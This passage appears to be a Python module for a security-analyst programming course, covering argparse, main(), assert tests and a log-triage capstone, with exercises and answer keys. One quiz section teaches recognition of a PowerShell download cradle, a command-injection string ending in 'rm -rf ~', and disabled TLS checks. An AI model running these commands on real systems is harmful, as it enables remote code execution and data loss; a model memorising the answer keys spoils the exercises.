"""Unit 14 - Building real tools: main(), command-line arguments, argparse, structure - plus a CySA+-style code-reading review and the capstone."""
from .course import Ex, Lesson, Unit, q, extend
from . import data as D


def _authlog(r, n=None):
    ips = [D.public_ip(r) for _ in range(4)]
    users = ["root", "admin"] + D.users(r, 3)
    return "\n".join(D.auth_line(r, ok=r.random() > 0.55, who=r.choice(users), src=r.choice(ips)) for _ in range(n or r.randrange(8, 16))) + "\n"


# ------------------------------------------------------------------ 14.1 main()
L1 = Lesson("14.1", "Structuring a script: main()", """
A real tool is more than a few lines at the top level. The standard shape:

```python
\"\"\"failcount.py - count failed SSH logins per source IP.\"\"\"
import sys

THRESHOLD = 5                      # settings in CAPITALS at the top


def parse(line):
    \"\"\"Return (result, user, ip) from an SSH auth line.\"\"\"
    parts = line.split()
    return parts[3], parts[6], parts[8]


def main():
    counts = {}
    with open("auth.log", encoding="utf-8") as f:
        for line in f:
            if line.strip():
                result, user, ip = parse(line)
                if result == "Failed":
                    counts[ip] = counts.get(ip, 0) + 1
    for ip, n in sorted(counts.items()):
        if n >= THRESHOLD:
            print(ip, n)
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

- **Docstring** at the top says what the tool does.
- **Constants** (settings) in CAPITALS near the top, so they're easy to find and change.
- **Small functions** that each do one job, and a `main()` that ties them together.
- `if __name__ == "__main__":` runs `main()` only when the file is **run** - not when another script **imports** it to reuse `parse()`.
- `sys.exit(main())`: a tool's **exit code** tells other programs whether it worked (0 = success).
""", [
    Ex("14.1a", "write", "Give it a main()", "Restructure: write a function `count_failed(path)` that returns how many lines in the file contain `Failed`, and a `main()` that prints `failed: <n>` for `auth.log`. Call `main()` under `if __name__ == \"__main__\":`.",
       make=lambda r: {"log": _authlog(r)}, files=lambda v: {"auth.log": v["log"]},
       solution='def count_failed(path):\n    n = 0\n    with open(path, encoding="utf-8") as f:\n        for line in f:\n            if "Failed" in line:\n                n += 1\n    return n\n\n\ndef main():\n    print(f"failed: {count_failed(\'auth.log\')}")\n\n\nif __name__ == "__main__":\n    main()',
       probe='print("check:", count_failed("auth.log"))', hints=["count_failed returns the number; main() prints it.", 'if __name__ == "__main__": main()']),
    Ex("14.1b", "mcq", "Why __name__?", 'Another script does `from failcount import parse`. What does `if __name__ == "__main__":` change?',
       options=["main() doesn't run on import - only parse() is borrowed", "main() runs twice: once on import and once on start", "parse() can no longer be imported by other scripts",
                "Nothing - the check only matters when running on Linux"], answer=0,
       why='When a file is imported, its __name__ is its module name, not "__main__". So the tool only runs when started directly - other scripts can reuse its functions safely.'),
], key=["Docstring, CAPITAL constants, small functions, main()", 'if __name__ == "__main__": main() - runs only when started directly', "sys.exit(main()) returns an exit code (0 = OK)"])

# ------------------------------------------------------------------ 14.2 command-line arguments
L2 = Lesson("14.2", "Command-line arguments: sys.argv and argparse", """
Tools take their input from the command line: `python failcount.py auth.log --threshold 3`. The raw words are in `sys.argv`
(`sys.argv[0]` is the script's name):

```python
import sys
print(sys.argv)          # ['failcount.py', 'auth.log', '--threshold', '3']
```

Parsing that by hand gets messy fast. `argparse` does it properly - and writes `--help` for you:

```python
import argparse

p = argparse.ArgumentParser(description="Count failed SSH logins per IP.")
p.add_argument("logfile", help="path to the auth log")                       # required, by position
p.add_argument("-t", "--threshold", type=int, default=5, help="alert level")  # optional, with a default
p.add_argument("--json", action="store_true", help="output JSON")            # a True/False switch
args = p.parse_args()

print(args.logfile, args.threshold, args.json)
```

- Positional arguments are required; `--options` are optional.
- `type=int` converts for you - and rejects `--threshold abc` with a clear error.
- `action="store_true"` makes a flag: present = True, absent = False.

In these exercises the game runs your script **with arguments** - shown above the editor ("The game runs your script as ...").
""", [
    Ex("14.2a", "write", "Read sys.argv", "The game runs your script with two arguments: a host name and a port. Print `target: <host>:<port>` using `sys.argv`.",
       make=lambda r: {"h": D.host(r), "p": D.port(r)}, argv=lambda v: [v["h"], str(v["p"])],
       solution='import sys\n\nprint(f"target: {sys.argv[1]}:{sys.argv[2]}")', hints=["sys.argv[0] is the script; the arguments start at index 1.", 'print(f"target: {sys.argv[1]}:{sys.argv[2]}")']),
    Ex("14.2b", "write", "argparse basics", "Use `argparse`: a positional `logfile` and an optional `--keyword` (default `Failed`). Print how many lines of the log file contain the keyword.",
       make=lambda r: {"log": _authlog(r), "k": r.choice(["Failed", "Accepted", "root", None])}, files=lambda v: {"auth.log": v["log"]},
       argv=lambda v: ["auth.log"] + (["--keyword", v["k"]] if v["k"] else []),
       solution='import argparse\n\np = argparse.ArgumentParser()\np.add_argument("logfile")\np.add_argument("--keyword", default="Failed")\nargs = p.parse_args()\n\nn = 0\nwith open(args.logfile, encoding="utf-8") as f:\n    for line in f:\n        if args.keyword in line:\n            n += 1\nprint(n)',
       hints=['p.add_argument("logfile") and p.add_argument("--keyword", default="Failed").', "args = p.parse_args(), then use args.logfile and args.keyword."],
       cases=[{"k": None}, {"k": "root"}]),
    Ex("14.2c", "write", "Numbers and flags", "Use `argparse`: `--threshold` (an int, default 3) and a `--quiet` flag. The given `counts` dict maps IPs to failures. Print each IP at or over the threshold as `<ip> <n>` (sorted by IP) - unless `--quiet` is given, in which case print only how many there are.",
       make=lambda r: {"c": {D.public_ip(r): r.randrange(0, 12) for _ in range(5)}, "t": r.choice([None, 2, 5, 8]), "q": r.random() < 0.4},
       given=lambda v: f"counts = {q(v['c'])}", argv=lambda v: (["--threshold", str(v["t"])] if v["t"] else []) + (["--quiet"] if v["q"] else []),
       solution='import argparse\n\np = argparse.ArgumentParser()\np.add_argument("--threshold", type=int, default=3)\np.add_argument("--quiet", action="store_true")\nargs = p.parse_args()\n\n'
                'hits = sorted(ip for ip, n in counts.items() if n >= args.threshold)\nif args.quiet:\n    print(len(hits))\nelse:\n    for ip in hits:\n        print(ip, counts[ip])',
       hints=['type=int converts the value; action="store_true" makes a flag.', "Collect the IPs at/over the threshold, then print depending on args.quiet."],
       cases=[{"t": None, "q": False}, {"t": 5, "q": True}, {"t": 2, "q": False}]),
], key=["sys.argv[1:] are the arguments", 'argparse: add_argument("name") / add_argument("--opt", type=int, default=...)', 'action="store_true" for flags; args = p.parse_args()'])

# ------------------------------------------------------------------ 14.3 exam-style code reading
L3 = Lesson("14.3", "Reading code like the exam asks", """
CySA+ doesn't ask you to write code - it shows you a short script (Python, PowerShell or Bash) or a log-parsing one-liner and asks **what it
does**, **what it would find**, or **what's wrong with it**. Everything in this Academy prepares you for that. The method:

1. **Find the input.** What file, log, variable or argument does it read?
2. **Find the loop and the condition.** What is it looking for in each line or item?
3. **Find the output.** What does it print, write, block or send - and where?
4. **Name the purpose** in security terms: "it detects brute force", "it extracts IOCs", "it exfiltrates data to a remote server", "it's a
   port scanner".
5. **Check for red flags**: hard-coded credentials, disabled TLS verification, `eval`/`exec` on input, shell commands built from input,
   Base64 blobs being decoded and run, connections to odd hosts or ports.

The exercises here are exam-style: read the code, pick what it does. Take your time on each one - read it the way the method says.
""", [
    Ex("14.3a", "mcq", "What does it do?", "What is this script's purpose?\n\n```python\nimport re, collections\nhits = collections.Counter()\nfor line in open(\"access.log\"):\n    m = re.search(r\"^(\\S+) .* \\\"POST /wp-login.php\", line)\n    if m:\n        hits[m.group(1)] += 1\nfor ip, n in hits.items():\n    if n > 20:\n        print(\"block\", ip)\n```",
       options=["Detect IPs brute-forcing a WordPress login and list them for blocking", "Block every visitor to the WordPress site", "Count how many pages each user visited",
                "Delete failed WordPress login attempts from the log"], answer=0,
       why="It counts POSTs to /wp-login.php per source IP (the first field) and flags IPs with more than 20 - a brute-force detector for WordPress logins."),
    Ex("14.3b", "mcq", "Spot the red flag", "Which line of this script is the biggest security problem?\n\n```python\nimport os, sys\nhost = sys.argv[1]\nos.system(\"ping -c 1 \" + host)\n```",
       options=["os.system(...) - input like '8.8.8.8; rm -rf ~' runs an extra command", "import os - the os module gives scripts far too much power",
                "sys.argv[1] - reading command-line arguments is always unsafe", "ping -c 1 - a single ping can't prove that a host is up"], answer=0,
       why="Building a shell command from user input lets the input add its own commands. Use subprocess.run([\"ping\", \"-c\", \"1\", host]) (a list, no shell) and validate the host."),
    Ex("14.3c", "mcq", "Malicious or not?", "An EDR alert shows this PowerShell, decoded from `-EncodedCommand`. What is it doing?\n\n```powershell\n$c = New-Object Net.WebClient\n$d = $c.DownloadString('http://203.0.113.9/a.ps1')\nIEX $d\n```",
       options=["Downloading a remote script and running it in memory (a download cradle)", "Checking Microsoft's servers for pending Windows updates",
                "Uploading a local file to a web server for safekeeping", "Testing whether the internet connection is working properly"], answer=0,
       why="DownloadString fetches remote code and IEX (Invoke-Expression) executes it without touching disk - a classic malware 'download cradle'."),
    Ex("14.3d", "mcq", "What will it find?", "What does this Bash one-liner output?\n\n```bash\ngrep 'Failed password' /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr | head -5\n```",
       options=["The 5 source IPs with the most failed SSH logins, with counts", "The 5 most recent failed SSH logins, newest first",
                "5 users picked at random from the failed logins", "Every log line that contains a password, limited to 5"],
       answer=0, why="grep keeps failed logins, awk takes field 11 (the source IP in this log format), uniq -c counts each, sort -nr ranks them, head -5 keeps the top five."),
    Ex("14.3e", "mcq", "Fix the weakness", "This script calls a threat-intel API. What should change?\n\n```python\nimport requests\nAPI_KEY = \"9f8e7d6c5b4a\"\nr = requests.get(\"https://intel.example/api/ip/\" + ip, headers={\"key\": API_KEY}, verify=False)\n```",
       options=["Move the key out of the code and stop disabling certificate checks", "Switch to http:// so the request is simpler and faster",
                "Send the API key in the URL instead of in a header", "Nothing - verify=False only makes it faster, which is fine"], answer=0,
       why="Hard-coded secrets leak through source control and screenshots; verify=False disables TLS certificate validation, allowing man-in-the-middle attacks."),
    Ex("14.3f", "predict", "Trace a real-looking script", "Type exactly what this prints.",
       make=lambda r: {"l": [f"{D.public_ip(r) if r.random() < 0.6 else D.private_ip(r)} {r.choice(['200', '401', '403', '200'])}" for _ in range(5)]},
       code=lambda v: "lines = " + q(v["l"]) + "\nbad = {}\nfor line in lines:\n    ip, status = line.split()\n    if status in (\"401\", \"403\") and not ip.startswith((\"10.\", \"192.168.\", \"172.\")):\n        bad[ip] = bad.get(ip, 0) + 1\nprint(len(bad))\nprint(sorted(bad))"),
], key=["Input -> loop/condition -> output -> purpose -> red flags", "Red flags: hard-coded secrets, verify=False, eval/exec or shell commands built from input, decoded blobs being run",
        "Download cradle: download + execute in memory (IEX)"])

# ================================================================== more practice (content version 3)
GUARD = '\n\n\nif __name__ == "__main__":\n    main()'
extend(L1, [
    Ex("14.1c", "write", "Settings at the top", "Put a constant `THRESHOLD = 4` at the top. Write `flagged(counts)` that returns a sorted list of the IPs in `counts` with at least `THRESHOLD` failures, and a `main()` that prints each one. Call `main()` under the `__name__` check.",
       make=lambda r: {"c": {D.public_ip(r): r.randrange(0, 9) for _ in range(5)}}, given=lambda v: f"counts = {q(v['c'])}",
       solution='THRESHOLD = 4\n\n\ndef flagged(counts):\n    return sorted(ip for ip, n in counts.items() if n >= THRESHOLD)\n\n\ndef main():\n    for ip in flagged(counts):\n        print(ip)' + GUARD,
       probe='print("check:", flagged({"1.1.1.1": 4, "2.2.2.2": 3}))', hints=["THRESHOLD = 4 goes near the top, in capitals.", "main() just loops over flagged(counts) and prints."], v=3),
    Ex("14.1d", "write", "An exit code", "Write `main()` that prints how many lines of `auth.log` contain `Failed` and **returns** 1 if there were any, 0 if not. Under the `__name__` check, print `exit code <n>` with what `main()` returned. (A real tool would pass it to `sys.exit()`.)",
       make=lambda r: {"log": _authlog(r, r.randrange(1, 6))}, files=lambda v: {"auth.log": v["log"]},
       solution='def main():\n    n = 0\n    with open("auth.log", encoding="utf-8") as f:\n        for line in f:\n            if "Failed" in line:\n                n += 1\n    print(n)\n    return 1 if n else 0\n\n\nif __name__ == "__main__":\n    print("exit code", main())',
       hints=["return 1 if n else 0", 'print("exit code", main()) calls main and prints what it returned.'],
       cases=[{"log": "d t sshd: Accepted password for a from 1.1.1.1 port 1\n"}], v=3),
    Ex("14.1e", "write", "A usage message", "Write `main()`: if the script got no arguments, print `usage: scan.py <host>` and return 2; otherwise print `scanning <host>` (the first argument) and return 0. Under the `__name__` check, print `exit code <n>` with what it returned.",
       make=lambda r: {"a": r.choice([[], [D.host(r)], [D.ip(r), "--fast"]])}, argv=lambda v: v["a"],
       solution='import sys\n\n\ndef main():\n    if len(sys.argv) < 2:\n        print("usage: scan.py <host>")\n        return 2\n    print("scanning", sys.argv[1])\n    return 0\n\n\nif __name__ == "__main__":\n    print("exit code", main())',
       hints=["len(sys.argv) < 2 means no arguments (argv[0] is the script).", "Exit code 2 is the usual one for wrong usage."], cases=[{"a": []}, {"a": ["WS-0142"]}], v=3),
    Ex("14.1f", "write", "Split it into functions", "Write `load(path)` (returns a list of the non-blank lines, stripped), `failed_ips(lines)` (returns a sorted list of the different IPs - word 8 - on Failed lines) and `main()` that prints each IP from `auth.log`. Use the `__name__` check.",
       make=lambda r: {"log": _authlog(r).replace("\n", "\n\n", 2)}, files=lambda v: {"auth.log": v["log"]},
       solution='def load(path):\n    with open(path, encoding="utf-8") as f:\n        return [line.strip() for line in f if line.strip()]\n\n\ndef failed_ips(lines):\n    return sorted({l.split()[8] for l in lines if l.split()[3] == "Failed"})\n\n\ndef main():\n    for ip in failed_ips(load("auth.log")):\n        print(ip)' + GUARD,
       probe='print("check:", len(load("auth.log")), failed_ips(["d t sshd: Failed password for a from 9.9.9.9 port 1"]))',
       hints=["Each function does one job and returns its result.", "main() chains them: failed_ips(load(\"auth.log\"))."], v=3),
])

extend(L2, [
    Ex("14.2d", "write", "Every argument", "The game runs your script with some arguments. Print how many there are, then each one on its own line.",
       make=lambda r: {"a": r.sample([D.host(r), D.ip(r), "--verbose", str(D.port(r)), "scan"], r.randrange(1, 5))}, argv=lambda v: v["a"],
       solution="import sys\n\nprint(len(sys.argv) - 1)\nfor a in sys.argv[1:]:\n    print(a)",
       hints=["sys.argv[0] is the script name - don't count it.", "sys.argv[1:] is just the arguments."], v=3),
    Ex("14.2e", "write", "Allowed choices", "Use `argparse` with a `--format` option that only accepts `text` or `csv` (`choices=`), default `text`. Print each host in `hosts`: one per line for text, or all on one line joined with commas for csv.",
       make=lambda r: {"h": r.sample(D.HOSTS, r.randrange(2, 5)), "f": r.choice([None, "text", "csv"])}, given=lambda v: f"hosts = {q(v['h'])}",
       argv=lambda v: ["--format", v["f"]] if v["f"] else [],
       solution='import argparse\n\np = argparse.ArgumentParser()\np.add_argument("--format", choices=["text", "csv"], default="text")\nargs = p.parse_args()\n\nif args.format == "csv":\n    print(",".join(hosts))\nelse:\n    for h in hosts:\n        print(h)',
       hints=['choices=["text", "csv"] rejects anything else with an error.', "Branch on args.format."], cases=[{"f": None}, {"f": "csv"}], v=3),
    Ex("14.2f", "write", "One or more targets", "Use `argparse` with a positional `targets` that takes **one or more** values (`nargs=\"+\"`). Print how many targets there are, then the targets sorted, one per line.",
       make=lambda r: {"t": [D.ip(r) for _ in range(r.randrange(1, 5))]}, argv=lambda v: v["t"],
       solution='import argparse\n\np = argparse.ArgumentParser()\np.add_argument("targets", nargs="+")\nargs = p.parse_args()\n\nprint(len(args.targets))\nfor t in sorted(args.targets):\n    print(t)',
       hints=['nargs="+" collects every value into a list.', "args.targets is a list."], v=3),
])

# ------------------------------------------------------------------ 14.4 testing with assert (new lesson)
L4 = Lesson("14.4", "Testing your code with assert", """
How do you know `parse()` still works after you changed it? **Test it.** The simplest test is `assert`: it does nothing when the condition
is True, and raises `AssertionError` when it's False:

```python run
def defang(s):
    return s.replace(".", "[.]")

assert defang("evil.test") == "evil[.]test"
assert defang("") == ""
assert defang("a.b.c") == "a[.]b[.]c", "every dot, not just the first"
print("all tests passed")
```

Good tests check the **edge cases** - empty input, the exact boundary (`4.0` when the rule is "4.0 and up"), the biggest and smallest
values - because that's where bugs live.

Put tests in functions named `test_...` so you can run them all. That's exactly the layout the **pytest** tool expects - with pytest
installed, `pytest` finds and runs every `test_` function for you:

```python run
def is_private(ip):
    return ip.startswith(("10.", "192.168."))

def test_is_private():
    assert is_private("10.0.0.1")
    assert not is_private("8.8.8.8")

for test in [test_is_private]:
    try:
        test()
        print(test.__name__, "PASS")
    except AssertionError:
        print(test.__name__, "FAIL")
```

Use `assert` for **tests**, not for checking user input in real tools: Python skips every `assert` when run with `-O`. For input, `raise
ValueError` (Unit 9).
""", [
    Ex("14.4a", "write", "Write it, test it", "Write `to_mb(n)` that returns `n` bytes in megabytes (1024 x 1024) rounded to 2 places. Add at least three `assert` lines that test it, then print `tests passed`.",
       make=lambda r: {"t": [r.randrange(1, 9_000_000_000) for _ in range(2)]}, starter="def to_mb(n):\n    pass\n\n\n# your asserts here\n",
       solution='def to_mb(n):\n    return round(n / 1024 / 1024, 2)\n\n\nassert to_mb(0) == 0\nassert to_mb(1048576) == 1\nassert to_mb(1572864) == 1.5\nprint("tests passed")',
       probe=lambda v: "\n".join(f"print(to_mb({t}))" for t in v["t"]),
       hints=["1048576 bytes is exactly 1 MB - a good test value.", "assert to_mb(1048576) == 1"], v=3),
    Ex("14.4b", "write", "Catch the bug", "`rating(score)` (gray box) is meant to give `none` for 0, `low` below 4.0, `medium` below 7.0, `high` below 9.0, else `critical`. For each score in `checks`, assert it gives the expected rating; print `FAIL <score>` for each assert that fails (catch `AssertionError`), then `done`.",
       make=lambda r: {"x": 1},
       given='def rating(score):\n    if score == 0:\n        return "none"\n    if score < 4.0:\n        return "low"\n    if score <= 7.0:\n        return "medium"\n    if score < 9.0:\n        return "high"\n    return "critical"\n\n\n'
             'checks = [(0, "none"), (3.9, "low"), (4.0, "medium"), (6.9, "medium"), (7.0, "high"), (8.9, "high"), (9.0, "critical")]',
       solution='for score, expected in checks:\n    try:\n        assert rating(score) == expected\n    except AssertionError:\n        print("FAIL", score)\nprint("done")',
       hints=["Unpack each (score, expected) pair.", "try: assert rating(score) == expected / except AssertionError: print(\"FAIL\", score)"], v=3),
    Ex("14.4c", "fix", "Make the tests pass", "The tests at the bottom fail. The tests are right - fix `mask()`.",
       make=lambda r: {"t": ["hunter2pass", "abcdefgh"]},
       bug='def mask(secret, keep=4):\n    return "*" * (len(secret) - keep) + secret[:keep]\n\n\nassert mask("hunter2pass") == "*******pass"\nassert mask("abcd") == "abcd"\nassert mask("abcdef", 2) == "****ef"\nprint("tests passed")\n',
       solution='def mask(secret, keep=4):\n    return "*" * (len(secret) - keep) + secret[-keep:]\n\n\nassert mask("hunter2pass") == "*******pass"\nassert mask("abcd") == "abcd"\nassert mask("abcdef", 2) == "****ef"\nprint("tests passed")',
       hints=["Which characters should stay visible: the first ones or the last ones?", "secret[-keep:] is the last keep characters."], v=3),
    Ex("14.4d", "write", "Code to fit the tests", "Write `parse_kv(line)` so the hidden tests pass: it turns `\"user=alice ip=10.0.0.5\"` into `{'user': 'alice', 'ip': '10.0.0.5'}`, ignores words without `=`, and returns `{}` for an empty line.",
       make=lambda r: {"u": D.user(r), "i": D.ip(r)}, starter="def parse_kv(line):\n    pass\n",
       solution='def parse_kv(line):\n    d = {}\n    for word in line.split():\n        if "=" in word:\n            k, v = word.split("=", 1)\n            d[k] = v\n    return d',
       probe=lambda v: f'assert parse_kv("") == {{}}\nassert parse_kv("user={v["u"]} ip={v["i"]}") == {{"user": {v["u"]!r}, "ip": {v["i"]!r}}}\nassert parse_kv("noise user={v["u"]}") == {{"user": {v["u"]!r}}}\nassert parse_kv("url=http://x?a=1") == {{"url": "http://x?a=1"}}\nprint("hidden tests passed")',
       hints=['Skip words that have no "=".', 'split("=", 1) splits only at the first "=", so values can contain "=" too.'], v=3),
    Ex("14.4e", "write", "Edge cases", "Write `top_n(counts, n)` returning the `n` keys with the biggest values (ties alphabetical). Then write `test_top_n()` with asserts for: a normal case, an empty dict (gives `[]`), and `n` bigger than the dict. Call it and print `ok`.",
       make=lambda r: {"c": {u: r.randrange(1, 9) for u in D.users(r, 4)}}, starter="def top_n(counts, n):\n    pass\n\n\ndef test_top_n():\n    pass\n",
       solution='def top_n(counts, n):\n    ranked = sorted(counts.items(), key=lambda kv: (-kv[1], kv[0]))\n    return [k for k, v in ranked[:n]]\n\n\ndef test_top_n():\n    assert top_n({"a": 1, "b": 5, "c": 3}, 2) == ["b", "c"]\n    assert top_n({}, 3) == []\n    assert top_n({"a": 1}, 5) == ["a"]\n\n\ntest_top_n()\nprint("ok")',
       probe=lambda v: f"print(top_n({v['c']!r}, 2))\nprint(top_n({{'b': 2, 'a': 2}}, 1))",
       hints=["Slicing past the end of a list is safe - [:5] of a 1-item list is that item.", "Call test_top_n() before printing ok."], v=3),
    Ex("14.4f", "write", "A tiny test runner", "`is_valid_port` (gray box) has a bug. Write `test_low()`, `test_high()` and `test_text()` that assert ports `1` and `0`, `65535` and `65536`, and `\"abc\"` behave correctly. Run all three and print `<name> PASS` or `<name> FAIL` for each.",
       make=lambda r: {"x": 1},
       given='def is_valid_port(s):\n    if not s.isdigit():\n        return False\n    return 1 <= int(s) < 65535',
       solution='def test_low():\n    assert is_valid_port("1")\n    assert not is_valid_port("0")\n\n\ndef test_high():\n    assert is_valid_port("65535")\n    assert not is_valid_port("65536")\n\n\ndef test_text():\n    assert not is_valid_port("abc")\n\n\nfor test in [test_low, test_high, test_text]:\n    try:\n        test()\n        print(test.__name__, "PASS")\n    except AssertionError:\n        print(test.__name__, "FAIL")',
       hints=["Functions are values - put them in a list and call each.", "test.__name__ is the function's name."], v=3),
], key=["assert condition, \"message\" - AssertionError when False", "Test the edge cases: empty, boundaries, too big", "test_ functions = the pytest layout",
        "assert is for tests; raise ValueError for user input"], v=3)

# ------------------------------------------------------------------ 14.5 review (new lesson)
L5 = Lesson("14.5", "Unit review: tool-building drills", """
No new reading - just reps before the capstone. Small, complete tools: arguments in, functions in the middle, clear output out.
""", [
    Ex("14.5a", "write", "grep, but yours", "Use `argparse`: positional `pattern` and `logfile`, and an `-i` flag for ignoring case. Print every line of the log containing the pattern (stripped), then `<n> matches`.",
       make=lambda r: {"log": _authlog(r), "p": r.choice(["failed", "Failed", "root", "ROOT"]), "i": r.random() < 0.5}, files=lambda v: {"auth.log": v["log"]},
       argv=lambda v: [v["p"], "auth.log"] + (["-i"] if v["i"] else []),
       solution='import argparse\n\np = argparse.ArgumentParser()\np.add_argument("pattern")\np.add_argument("logfile")\np.add_argument("-i", action="store_true")\nargs = p.parse_args()\n\nn = 0\nwith open(args.logfile, encoding="utf-8") as f:\n    for line in f:\n        line = line.strip()\n        hay, needle = (line.lower(), args.pattern.lower()) if args.i else (line, args.pattern)\n        if needle in hay:\n            print(line)\n            n += 1\nprint(n, "matches")',
       hints=["Lowercase both sides when -i is on.", 'action="store_true" for -i.'], cases=[{"p": "FAILED", "i": True}, {"p": "FAILED", "i": False}], v=3),
    Ex("14.5b", "write", "Hash checker tool", "Use `argparse`: one or more file names (`nargs=\"+\"`). Print `<name> <sha256>` for each, or `<name> missing` if it doesn't exist.",
       make=lambda r: (lambda have: {"have": have, "a": sorted(have) + ["gone.bin"]})({n: "".join(r.choice("abc123") for _ in range(r.randrange(5, 40))) for n in r.sample(["a.bin", "b.exe", "c.dll"], 2)}),
       files=lambda v: v["have"], argv=lambda v: v["a"],
       solution='import argparse\nimport hashlib\n\np = argparse.ArgumentParser()\np.add_argument("files", nargs="+")\nargs = p.parse_args()\n\nfor name in args.files:\n    try:\n        with open(name, "rb") as f:\n            print(name, hashlib.sha256(f.read()).hexdigest())\n    except FileNotFoundError:\n        print(name, "missing")',
       hints=['nargs="+" for the file list.', "try/except FileNotFoundError around each open."], v=3),
    Ex("14.5c", "write", "IOC defanger", "Write `defang(s)` and `main()`. `main()` reads `iocs.txt` (one per line, skip blanks) and prints each defanged (`http` → `hxxp`, `.` → `[.]`). Use the `__name__` check.",
       make=lambda r: {"t": "\n".join(r.choice([D.url(r, True), D.public_ip(r), "", D.domain(r, True)]) for _ in range(r.randrange(3, 7))) + "\n"}, files=lambda v: {"iocs.txt": v["t"]},
       solution='def defang(s):\n    return s.replace("http", "hxxp").replace(".", "[.]")\n\n\ndef main():\n    with open("iocs.txt", encoding="utf-8") as f:\n        for line in f:\n            if line.strip():\n                print(defang(line.strip()))' + GUARD,
       probe='print("check:", defang("http://a.b"))', hints=["defang returns; main prints.", "Skip blank lines with if line.strip():"], v=3),
    Ex("14.5d", "write", "Port list parser", "Write `parse_ports(text)` that turns `\"22,80,8000-8003\"` into a sorted list of ints (ranges included, both ends). Raise `ValueError` for anything that isn't a valid port 1-65535.",
       make=lambda r: {"t": [f"22,{D.port(r)}", f"{(a := r.randrange(1000, 9000))}-{a + r.randrange(1, 4)},443", "80,abc", "70000", "5-3,1"]}, starter="def parse_ports(text):\n    pass\n",
       solution='def parse_ports(text):\n    ports = set()\n    for part in text.split(","):\n        if "-" in part:\n            a, b = part.split("-")\n            ports.update(range(int(a), int(b) + 1))\n        else:\n            ports.add(int(part))\n    for p in ports:\n        if p < 1 or p > 65535:\n            raise ValueError("bad port")\n    return sorted(ports)',
       probe=lambda v: "\n".join(f"try:\n    print(parse_ports({t!r}))\nexcept ValueError:\n    print('ValueError')" for t in v["t"]),
       hints=['Split on "," first, then check each part for "-".', "range(a, b + 1) includes both ends; int() already raises ValueError for text."], v=3),
    Ex("14.5e", "write", "Failures report tool", "Use `argparse`: positional `logfile`, `--min` int (default 1). Using functions, count Failed logins per user (word 6) and print users with at least `--min` failures as `<user> <n>`, most first (ties alphabetical).",
       make=lambda r: {"log": _authlog(r, r.randrange(10, 18)) + "".join(D.auth_line(r, ok=False, who="root") + "\n" for _ in range(3)), "m": r.choice([None, 2, 3])}, files=lambda v: {"auth.log": v["log"]},
       argv=lambda v: ["auth.log"] + (["--min", str(v["m"])] if v["m"] else []),
       solution='import argparse\n\n\ndef count_failures(path):\n    counts = {}\n    with open(path, encoding="utf-8") as f:\n        for line in f:\n            parts = line.split()\n            if len(parts) >= 9 and parts[3] == "Failed":\n                counts[parts[6]] = counts.get(parts[6], 0) + 1\n    return counts\n\n\ndef main():\n    p = argparse.ArgumentParser()\n    p.add_argument("logfile")\n    p.add_argument("--min", type=int, default=1)\n    args = p.parse_args()\n    counts = count_failures(args.logfile)\n    for user, n in sorted(counts.items(), key=lambda kv: (-kv[1], kv[0])):\n        if n >= args.min:\n            print(user, n)' + GUARD,
       hints=["One function counts, main() handles arguments and printing.", "args.min is already an int with type=int."], v=3),
    Ex("14.5f", "write", "Test your parser", "Write `parse_line(line)` returning `(result, user, ip)` from an SSH line, raising `ValueError` for lines under 9 words. Then write `test_parse_line()` checking a good line and that a short line raises (catch it inside the test). Call it and print `ok`.",
       make=lambda r: {"l": D.auth_line(r)}, starter="def parse_line(line):\n    pass\n\n\ndef test_parse_line():\n    pass\n",
       solution='def parse_line(line):\n    parts = line.split()\n    if len(parts) < 9:\n        raise ValueError("short line")\n    return parts[3], parts[6], parts[8]\n\n\ndef test_parse_line():\n    assert parse_line("d t sshd: Failed password for root from 1.2.3.4 port 1") == ("Failed", "root", "1.2.3.4")\n    try:\n        parse_line("too short")\n        assert False, "should have raised"\n    except ValueError:\n        pass\n\n\ntest_parse_line()\nprint("ok")',
       probe=lambda v: f"print(parse_line({v['l']!r}))",
       hints=["To test that something raises: call it in try, assert False after it, and pass in the except.", "assert parse_line(good) == (\"Failed\", \"root\", \"1.2.3.4\")"], v=3),
], v=3)


# ------------------------------------------------------------------ Capstone
def _cap_make(r):
    return {"log": _authlog(r, r.randrange(14, 26)), "t": r.choice([None, 2, 3, 4]), "top": r.choice([None, 2, 3]), "allow": r.random() < 0.5}


CAP = Ex("p14", "write", "Capstone: log-triage tool", """
Build a complete command-line triage tool - everything from the course in one script.

The game runs it as `python main.py auth.log [--threshold N] [--top N] [--allowlist allow.txt]` (see the exact command above the editor).

**Arguments** (argparse): positional `logfile`; `--threshold` int, default 3; `--top` int, default 3; `--allowlist` optional path to a
file of IPs (one per line) that must be ignored.

**Read** the log (SSH auth lines; skip blank and malformed lines - a valid line has at least 9 fields and `Failed`/`Accepted` as field 3).

**Print exactly:**

```
TRIAGE: auth.log
lines: 18 (skipped 0)
failed: 11  accepted: 7
top sources:
  203.0.113.9  5
  198.51.100.4 3
  ...
alerts:
  BRUTE FORCE 203.0.113.9 (5 failures)
  COMPROMISE? 198.51.100.4 -> alice
verdict: ESCALATE
```

- `lines`: valid lines read; `skipped`: non-blank lines that were malformed
- `top sources`: the `--top` IPs with the most failures (ties: IP ascending), each as `  {ip:<13}{n}`; allowlisted IPs are left out
- `alerts`, in this order, each section sorted by IP:
  - `BRUTE FORCE <ip> (<n> failures)` for every non-allowlisted IP with failures ≥ threshold
  - `COMPROMISE? <ip> -> <user>` for every non-allowlisted IP that had failures AND later an **Accepted** login (one line per IP, the user
    of its first Accepted login after a failure)
  - if neither kind exists, the single line `  none`
- `verdict`: `ESCALATE` if there's any COMPROMISE? alert, else `MONITOR` if any BRUTE FORCE, else `OK`
""", make=_cap_make, files=lambda v: dict({"auth.log": v["log"]}, **({"allow.txt": v["log"].split("\n")[0].split()[8] + "\n"} if v["allow"] else {})),
       argv=lambda v: ["auth.log"] + (["--threshold", str(v["t"])] if v["t"] else []) + (["--top", str(v["top"])] if v["top"] else []) + (["--allowlist", "allow.txt"] if v["allow"] else []),
       solution='"""Triage an SSH auth log: top attacking sources, brute force and possible compromise."""\nimport argparse\n\n\ndef parse(line):\n    parts = line.split()\n'
                '    if len(parts) < 9 or parts[3] not in ("Failed", "Accepted"):\n        raise ValueError("malformed")\n    return parts[3], parts[6], parts[8]\n\n\n'
                'def load_allow(path):\n    if not path:\n        return set()\n    with open(path, encoding="utf-8") as f:\n        return {line.strip() for line in f if line.strip()}\n\n\n'
